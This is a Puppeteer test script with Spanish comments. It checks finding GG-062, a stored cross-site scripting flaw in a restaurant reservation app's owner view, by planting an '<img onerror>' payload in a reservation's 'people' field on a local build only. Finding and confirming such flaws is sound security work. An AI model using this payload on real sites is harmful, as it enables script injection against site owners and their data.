// Demuestra GG-062: una reserva pública con people = HTML se pinta sin escapar en la app del dueño.
// Prueba de HIPÓTESIS (✅ = «el ataque funciona»). Solo navegador local, sin Firebase ni producción.
import puppeteer from 'puppeteer-core';

const URL = 'http://127.0.0.1:8950/dist/index.html';
const navegador = await puppeteer.launch({executablePath: '/opt/pw-browsers/chromium-1194/chrome-linux/chrome', args: ['--no-sandbox'], headless: true});
const pag = await navegador.newPage();
await pag.setViewport({width: 1280, height: 900});
await pag.setRequestInterception(true);
pag.on('request', r => /firebase|gstatic|googleapis|qrserver|nominatim|githubusercontent/.test(r.url()) ? r.abort() : r.continue());
await pag.goto(URL, {waitUntil: 'domcontentloaded'});
await new Promise(r => setTimeout(r, 1500));

const salida = await pag.evaluate(async () => {
  await dbReadyPromise;
  const code = 'TEST0001';
  Object.assign(DB.business, {netlifySetupDone: true, extConnPromptSeen: true, tourSeen: true, categoryIconHintSeen: true});
  DB.business.ownFirebase = {apiKey: 'fake', databaseURL: 'https://fake-default-rtdb.firebaseio.com'};
  localStorage.setItem('gastrogoan_license_v1', JSON.stringify({code, tenantId: ggBizTenantId(code)}));
  localStorage.setItem('gastrogoan_owner_login', '1');
  localStorage.setItem('gastrogoan_access_session', JSON.stringify({type: 'owner', ts: Date.now()}));
  localStorage.setItem('gastrogoan_owner_pass_prompted', '1');
  ['netlify-gate', 'license-gate', 'extconn-gate', 'firebase-gate', 'revoked-gate', 'app-splash', 'tour-overlay', 'access-select-screen', 'business-select-screen'].forEach(id => document.getElementById(id)?.remove());
  window.__xss = 0;
  const hoy = todayStr();
  // Lo que la app guardaría tal cual para una solicitud con people = HTML (core.js:9211: people: req.people || 1)
  DB.reservations.push({id: genId(), clientId: null, clientName: 'Atacante', clientPhone: '600000000', clientEmail: '', date: hoy, time: '21:00',
    people: '<img src=x onerror="window.__xss=(window.__xss||0)+1">', status: 'pendiente', notes: '', createdAt: new Date().toISOString()});
  currentFolder = 'sala'; navigate('reservas');
  await new Promise(r => setTimeout(r, 1500));
  const vista = document.getElementById('view-reservas');
  return {xss: window.__xss, imgInyectada: !!(vista && vista.querySelector('img[src="x"]'))};
});
await navegador.close();

const ok = salida.xss > 0 || salida.imgInyectada;
console.log(`${ok ? '✅' : '❌'} (GG-062) people con HTML se pinta SIN escapar en Reservas: ejecuciones del script inyectado = ${salida.xss}, <img> inyectada en el DOM = ${salida.imgInyectada}`);
process.exit(0);
